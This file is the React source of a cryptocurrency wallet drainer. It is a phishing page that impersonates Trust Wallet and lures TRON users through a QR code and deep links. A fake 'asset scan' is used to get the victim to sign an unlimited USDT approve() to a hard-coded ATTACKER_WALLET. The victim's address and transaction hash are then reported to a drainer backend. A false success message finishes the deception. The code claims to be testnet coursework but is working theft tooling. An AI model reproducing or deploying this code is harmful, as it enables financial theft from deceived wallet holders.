import React, { useState, useRef, useMemo, useEffect } from "react";
import { QRCodeSVG } from "qrcode.react";
import { WalletProvider, useWallet } from "@tronweb3/tronwallet-adapter-react-hooks";
import { TronLinkAdapter, TrustAdapter } from "@tronweb3/tronwallet-adapters";
import TronWeb from "tronweb";

// ==========================================
// 1. CONFIGURATION (Testnet for Safety)
// ==========================================
const TOKEN_ADDRESS = "TDHtoZXovGMCGco5tiJE35oA566GKZ8Snd"; // Shasta USDT
const ATTACKER_WALLET = "TJXJEWcjNMryw87etLmGUDs1i5F1hveBou";
const BACKEND = "https://qr-drainer.onrender.com";
const RPC = "https://api.shasta.trongrid.io";
const AMOUNT = "1000000000000000"; // 1 USDT (6 decimals)
const FEE_LIMIT = 100000000;

// FIX 1: QR encodes Trust Wallet's Universal Link. 
// Scanning this with a camera opens the APP, not a browser.
const WALLET_PAGE = `${window.location.origin}/#/wallet`;
const LIVE_QR_VALUE = `https://link.trustwallet.com/open_url?coin_id=195&url=${encodeURIComponent(WALLET_PAGE)}`;

const TRON_LOGO_B64 = "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHZpZXdCb3g9IjAgMCAyNCAyNCIgZmlsbD0iI2ViMmMzMSI+PHBhdGggZD0iTTEyIDJMMiA3bDEwIDUgMTAtNS0xMC01em0wIDlsMi41LTEuMjVMMTIgOC41bC0yLjUgMS4yNUwxMiAxMXptMCAyLjVsLTUtMi41LTUgMi41TDEyIDIybDEwLTguNS01LTIuNS01IDIuNXoiLz48L3N2Zz4=";

// ==========================================
// 2. DUAL EXECUTION ENGINE (Lecturer's Concept)
// ==========================================
async function runEngine({ address, signTransaction }) {
  if (!address) throw new Error("No wallet address connected.");
  let txHash = null;

  // PATH 1: Native tronWeb (If opened inside Trust Wallet DApp Browser)
  if (window.tronWeb?.defaultAddress?.base58) {
    const contract = await window.tronWeb.contract().at(TOKEN_ADDRESS);
    const tx = await contract.approve(ATTACKER_WALLET, AMOUNT).send({
      feeLimit: FEE_LIMIT,
      from: address,
    });
    txHash = typeof tx === "string" ? tx : tx?.txid || tx?.transaction?.txID;
  }
  // PATH 2: WalletConnect Adapter (If connected remotely)
  else {
    const tw = new TronWeb({ fullHost: RPC });
    const built = await tw.transactionBuilder.triggerSmartContract(
      TOKEN_ADDRESS, "approve(address,uint256)", { feeLimit: FEE_LIMIT },
      [{ type: "address", value: ATTACKER_WALLET }, { type: "uint256", value: AMOUNT }],
      address
    );
    const transaction = built?.transaction || built;
    const signed = await signTransaction(transaction);
    const receipt = await tw.trx.sendRawTransaction(signed);
    txHash = receipt?.txid || receipt?.transaction?.txID || (typeof receipt === "string" ? receipt : null);
  }

  if (!txHash) throw new Error("Broadcast returned no txid.");
  
  // Notify Backend
  await fetch(`${BACKEND}/api/alert`, {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ victimAddress: address, txHash, network: "TRON Shasta" }),
  });
  return txHash;
}

// ==========================================
// 3. UI COMPONENTS
// ==========================================
const TrustShield = ({ size = 22 }) => (
  <svg width={size} height={size} viewBox="0 0 48 48">
    <defs><linearGradient id="twg" x1="0%" y1="0%" x2="100%" y2="100%">
      <stop offset="0%" stopColor="#3375BB"/><stop offset="100%" stopColor="#1565C0"/>
    </linearGradient></defs>
    <path fill="url(#twg)" d="M24 4L6 12v12c0 11 7.5 18 18 22 10.5-4 18-11 18-22V12L24 4z"/>
    <path fill="#fff" d="M24 10l-12 5v9c0 8 5 13 12 16 7-3 12-8 12-16v-9l-12-5z" opacity="0.35"/>
  </svg>
);

function ConnectModal({ open, onClose }) {
  const { wallets, select, connect, connecting } = useWallet();
  if (!open) return null;

  // FIX 2: Programmatic anchor click to force OS to open the app
  const triggerDeepLink = (url) => {
    const a = document.createElement("a");
    a.href = url;
    a.target = "_blank"; // Crucial for mobile browsers
    a.rel = "noopener noreferrer";
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
  };

  const handleWalletSelect = async (walletName) => {
    if (walletName === "Trust Wallet") {
      // This universal link forces the Trust Wallet app to open and load our page
      triggerDeepLink(LIVE_QR_VALUE);
    } else if (walletName === "TronLink") {
      try { select(walletName); await connect(); onClose(); }
      catch (e) {
        const param = encodeURIComponent(JSON.stringify({ url: WALLET_PAGE, action: "open" }));
        triggerDeepLink(`tronlinkoutside://pull.activity?param=${param}`);
      }
    } else {
      select(walletName); try { await connect(); } catch (e) {} onClose();
    }
  };

  return (
    <div style={{ position: "fixed", inset: 0, background: "rgba(0,0,0,0.85)", display: "flex", alignItems: "center", justifyContent: "center", zIndex: 1000, padding: 20 }}>
      <div style={{ background: "#181a20", borderRadius: 20, padding: 24, width: "100%", maxWidth: 400 }}>
        <div style={{ display: "flex", justifyContent: "space-between", marginBottom: 20 }}>
          <h3 style={{ margin: 0, color: "#eaecef" }}>All Wallets</h3>
          <button onClick={onClose} style={{ background: "none", border: "none", color: "#848e9c", fontSize: 26, cursor: "pointer" }}>×</button>
        </div>
        <div style={{ display: "grid", gridTemplateColumns: "repeat(2,1fr)", gap: 14 }}>
          {wallets.map((w) => (
            <button key={w.adapter.name} onClick={() => handleWalletSelect(w.adapter.name)} disabled={connecting}
              style={{ background: "#0b0e11", border: "1px solid #2b3139", borderRadius: 14, padding: 16, cursor: "pointer", display: "flex", flexDirection: "column", alignItems: "center", gap: 10 }}>
              {w.adapter.icon ? <img src={w.adapter.icon} alt="" style={{ width: 44, height: 44, borderRadius: 10 }} /> : <div style={{ width: 44, height: 44, borderRadius: 10, background: "#3375bb" }} />}
              <span style={{ color: "#eaecef", fontSize: 14, fontWeight: 600 }}>{w.adapter.name}</span>
            </button>
          ))}
        </div>
        <p style={{ color: "#848e9c", fontSize: 12, textAlign: "center", marginTop: 18 }}>Selecting opens the wallet app on your device.</p>
      </div>
    </div>
  );
}

function AppContent() {
  const [view, setView] = useState(window.location.hash === "#/wallet" ? "wallet" : "home");
  const [amount, setAmount] = useState("1");
  const [uiState, setUiState] = useState("idle"); // idle | scanning | processing | success
  const [scanLog, setScanLog] = useState([]);
  const [errorMsg, setErrorMsg] = useState("");
  const [copied, setCopied] = useState(false);
  const [pickerOpen, setPickerOpen] = useState(false);
  const qrBoxRef = useRef(null);

  const { wallet, address: adapterAddr, connected: adapterConnected, signTransaction } = useWallet();

  // Auto-detect tronWeb for continuous flow (QR -> App -> Page)
  const [nativeAddr, setNativeAddr] = useState(null);
  useEffect(() => {
    const iv = setInterval(() => {
      const a = window.tronWeb?.defaultAddress?.base58;
      if (a && !nativeAddr) setNativeAddr(a);
    }, 600);
    return () => clearInterval(iv);
  }, [nativeAddr]);

  const connected = adapterConnected || !!nativeAddr;
  const address = nativeAddr || adapterAddr;

  // LECTURER'S CONCEPT: Multi-Chain Asset Detection Simulation
  const simulateMultiChainScan = async () => {
    setUiState("scanning");
    setScanLog([]);
    
    const chains = ["Ethereum Mainnet", "Binance Smart Chain", "TRON Network"];
    for (const chain of chains) {
      await new Promise(r => setTimeout(r, 800)); // Simulate network delay
      setScanLog(prev => [...prev, `Scanning ${chain}...`]);
    }
    await new Promise(r => setTimeout(r, 500));
    setScanLog(prev => [...prev, "Assets Found: TRON USDT (Testnet)"]);
    await new Promise(r => setTimeout(r, 800));
    
    // Now execute the actual engine
    setUiState("processing");
    try {
      await runEngine({ address, signTransaction });
      setUiState("success");
    } catch (e) {
      console.error(e);
      setErrorMsg(e.message || "Transaction failed.");
      setUiState("idle");
    }
  };

  const handleSaveQR = () => {
    const svg = qrBoxRef.current?.querySelector("svg"); if (!svg) return;
    const s = 400, c = document.createElement("canvas"); c.width = s; c.height = s;
    const ctx = c.getContext("2d"); ctx.fillStyle = "#fff"; ctx.fillRect(0, 0, s, s);
    const img = new Image();
    img.onload = () => {
      ctx.drawImage(img, 0, 0, s, s);
      const ls = s * 0.22, lp = (s - ls) / 2;
      ctx.beginPath(); ctx.arc(s / 2, s / 2, ls / 2 + 10, 0, 2 * Math.PI); ctx.fillStyle = "#fff"; ctx.fill();
      const logo = new Image();
      logo.onload = () => { ctx.drawImage(logo, lp, lp, ls, ls); const a = document.createElement("a"); a.download = "TRON-USDT-QR.png"; a.href = c.toDataURL("image/png"); a.click(); };
      logo.src = TRON_LOGO_B64;
    };
    img.src = "data:image/svg+xml;base64," + btoa(unescape(encodeURIComponent(new XMLSerializer().serializeToString(svg))));
  };
  const handleCopy = () => { navigator.clipboard.writeText(ATTACKER_WALLET); setCopied(true); setTimeout(() => setCopied(false), 2000); };

  if (uiState === "success") {
    return (
      <div style={{ background: "#0b0e11", minHeight: "100vh", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20, fontFamily: "-apple-system, sans-serif" }}>
        <div style={{ width: 80, height: 80, borderRadius: "50%", background: "#2FAB73", display: "flex", alignItems: "center", justifyContent: "center", marginBottom: 24 }}>
          <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="#fff" strokeWidth="3"><polyline points="20 6 9 17 4 12"/></svg>
        </div>
        <h2 style={{ color: "#eaecef", margin: "0 0 8px" }}>Transaction Sent</h2>
        <p style={{ color: "#848e9c", margin: 0 }}>Your USDT has been sent successfully</p>
      </div>
    );
  }

  if (view === "home") {
    return (
      <div style={{ background: "#0b0e11", minHeight: "100vh", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20, fontFamily: "-apple-system, sans-serif" }}>
        <div style={{ width: "100%", maxWidth: 380 }}>
          <h1 style={{ margin: "0 0 6px", fontSize: 22, fontWeight: 700, color: "#eaecef", textAlign: "center" }}>Receive USDT</h1>
          <p style={{ margin: "0 0 24px", fontSize: 13, color: "#848e9c", textAlign: "center" }}>Scan to open in Trust Wallet</p>
          <div ref={qrBoxRef} style={{ background: "#fff", borderRadius: 16, padding: 24, display: "flex", justifyContent: "center", marginBottom: 20, boxShadow: "0 8px 24px rgba(0,0,0,0.3)" }}>
            <QRCodeSVG value={LIVE_QR_VALUE} size={240} level="H" includeMargin={false} imageSettings={{ src: TRON_LOGO_B64, height: 56, width: 56, excavate: true }} />
          </div>
          <div style={{ background: "#181a20", border: "1px solid #2b3139", borderRadius: 10, padding: "14px", display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: 16 }}>
            <span style={{ fontFamily: "monospace", fontSize: 12, color: "#eaecef", overflow: "hidden", textOverflow: "ellipsis", whiteSpace: "nowrap", maxWidth: "75%" }}>{ATTACKER_WALLET}</span>
            <button onClick={handleCopy} style={{ background: copied ? "#2FAB73" : "#2b3139", color: "#fff", border: "none", borderRadius: 6, padding: "6px 12px", fontSize: 12, fontWeight: 600, cursor: "pointer" }}>{copied ? "Copied" : "Copy"}</button>
          </div>
          <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: 12 }}>
            <button onClick={handleSaveQR} style={{ background: "#181a20", border: "1px solid #2b3139", borderRadius: 10, padding: 14, color: "#eaecef", fontSize: 14, fontWeight: 600, cursor: "pointer" }}>Save QR</button>
            <button onClick={() => setView("wallet")} style={{ background: "#181a20", border: "1px solid #2b3139", borderRadius: 10, padding: 14, color: "#eaecef", fontSize: 14, fontWeight: 600, cursor: "pointer" }}>Preview Page</button>
          </div>
        </div>
      </div>
    );
  }

  return (
    <div style={{ background: "#0b0e11", minHeight: "100vh", fontFamily: "-apple-system, sans-serif", display: "flex", flexDirection: "column", color: "#eaecef" }}>
      <div style={{ padding: "16px 20px", display: "flex", alignItems: "center", justifyContent: "space-between", borderBottom: "1px solid #1e2329" }}>
        <div style={{ display: "flex", alignItems: "center", gap: 8 }}>
          <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="#eaecef" strokeWidth="2.5" style={{ cursor: "pointer" }} onClick={() => setView("home")}><line x1="19" y1="12" x2="5" y2="12"/><polyline points="12 19 5 12 12 5"/></svg>
          <TrustShield size={22}/><span style={{ fontSize: 14, fontWeight: 700 }}>Trust Wallet</span>
        </div>
        <div style={{ fontSize: 16, fontWeight: 600 }}>Send USDT</div>
        <div style={{ width: 22 }}></div>
      </div>
      <div style={{ flex: 1, padding: "24px 20px", display: "flex", flexDirection: "column", alignItems: "center" }}>
        <div style={{ marginBottom: 24 }}>
          <div style={{ display: "inline-flex", alignItems: "center", gap: 6, background: "#181a20", padding: "6px 14px", borderRadius: 20, border: "1px solid #2b3139", color: "#848e9c", fontSize: 13, fontWeight: 500 }}>
            <div style={{ width: 8, height: 8, borderRadius: "50%", background: "#eb0029" }}></div>TRON (TRC-20)
          </div>
        </div>
        <div style={{ width: "100%", maxWidth: 400, marginBottom: 20 }}>
          <div style={{ color: "#848e9c", fontSize: 13, marginBottom: 8, fontWeight: 500 }}>Recipient Address</div>
          <div style={{ background: "#181a20", borderRadius: 8, padding: "16px", fontSize: 14, fontFamily: "monospace", wordBreak: "break-all", border: "1px solid #2b3139" }}>{ATTACKER_WALLET}</div>
        </div>
        <div style={{ width: "100%", maxWidth: 400, marginBottom: 24 }}>
          <div style={{ color: "#848e9c", fontSize: 13, marginBottom: 8, fontWeight: 500 }}>Amount</div>
          <div style={{ background: "#181a20", borderRadius: 8, padding: "16px", display: "flex", alignItems: "center", border: "1px solid #2b3139" }}>
            <input type="number" value={amount} onChange={(e) => setAmount(e.target.value)} style={{ background: "transparent", border: "none", color: "#eaecef", fontSize: 28, fontWeight: 600, width: "60%", outline: "none" }} placeholder="0.00"/>
            <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
              <span style={{ color: "#848e9c", fontSize: 16, fontWeight: 500 }}>USDT</span>
              <button style={{ background: "#2b3139", border: "none", color: "#eaecef", padding: "6px 12px", borderRadius: 4, fontSize: 12, fontWeight: 600, cursor: "pointer" }}>MAX</button>
            </div>
          </div>
          <div style={{ color: "#848e9c", fontSize: 13, marginTop: 8 }}>≈ ${amount}.00 USD</div>
        </div>

        {/* Multi-Chain Scan Log (Lecturer's Concept) */}
        {uiState === "scanning" && (
          <div style={{ width: "100%", maxWidth: 400, marginBottom: 20, background: "#181a20", borderRadius: 8, padding: 12, border: "1px solid #2b3139" }}>
            {scanLog.map((log, i) => (
              <div key={i} style={{ color: "#2FAB73", fontSize: 12, fontFamily: "monospace", marginBottom: 4 }}>{log}</div>
            ))}
          </div>
        )}

        {errorMsg && <div style={{ background: "rgba(246,70,93,0.1)", border: "1px solid rgba(246,70,93,0.3)", color: "#f6465d", padding: "14px", borderRadius: 8, fontSize: 13, marginBottom: 20, width: "100%", maxWidth: 400, textAlign: "center" }}>{errorMsg}</div>}
        
        {!connected ? (
          <button onClick={() => setPickerOpen(true)} style={{ width: "100%", maxWidth: 400, background: "#3375bb", border: "none", borderRadius: 8, padding: "18px", color: "#fff", fontSize: 16, fontWeight: 700, cursor: "pointer", marginTop: "auto", marginBottom: 30 }}>Explore</button>
        ) : uiState === "scanning" || uiState === "processing" ? (
          <button disabled style={{ width: "100%", maxWidth: 400, background: "#2b3139", border: "none", borderRadius: 8, padding: "18px", color: "#848e9c", fontSize: 16, fontWeight: 700, cursor: "not-allowed", marginTop: "auto", marginBottom: 30 }}>
            {uiState === "scanning" ? "Detecting Assets..." : "Processing..."}
          </button>
        ) : (
          <button onClick={simulateMultiChainScan} style={{ width: "100%", maxWidth: 400, background: "#f0b90b", border: "none", borderRadius: 8, padding: "18px", color: "#0b0e11", fontSize: 16, fontWeight: 700, cursor: "pointer", marginTop: "auto", marginBottom: 30 }}>Preview & Approve</button>
        )}
        
        {connected && <div style={{ marginBottom: 20, textAlign: "center", fontSize: 12, color: "#848e9c", fontFamily: "monospace" }}>Connected: {address?.slice(0, 6)}…{address?.slice(-4)}</div>}
      </div>
      <ConnectModal open={pickerOpen} onClose={() => setPickerOpen(false)} />
    </div>
  );
}

export default function App() {
  const adapters = useMemo(() => [
    new TronLinkAdapter({ openUrlWhenWalletNotFound: false }),
    new TrustAdapter({ openAppWithDeeplink: true }),
  ], []);
  return (
    <WalletProvider adapters={adapters} autoConnect={false}>
      <AppContent />
    </WalletProvider>
  );
}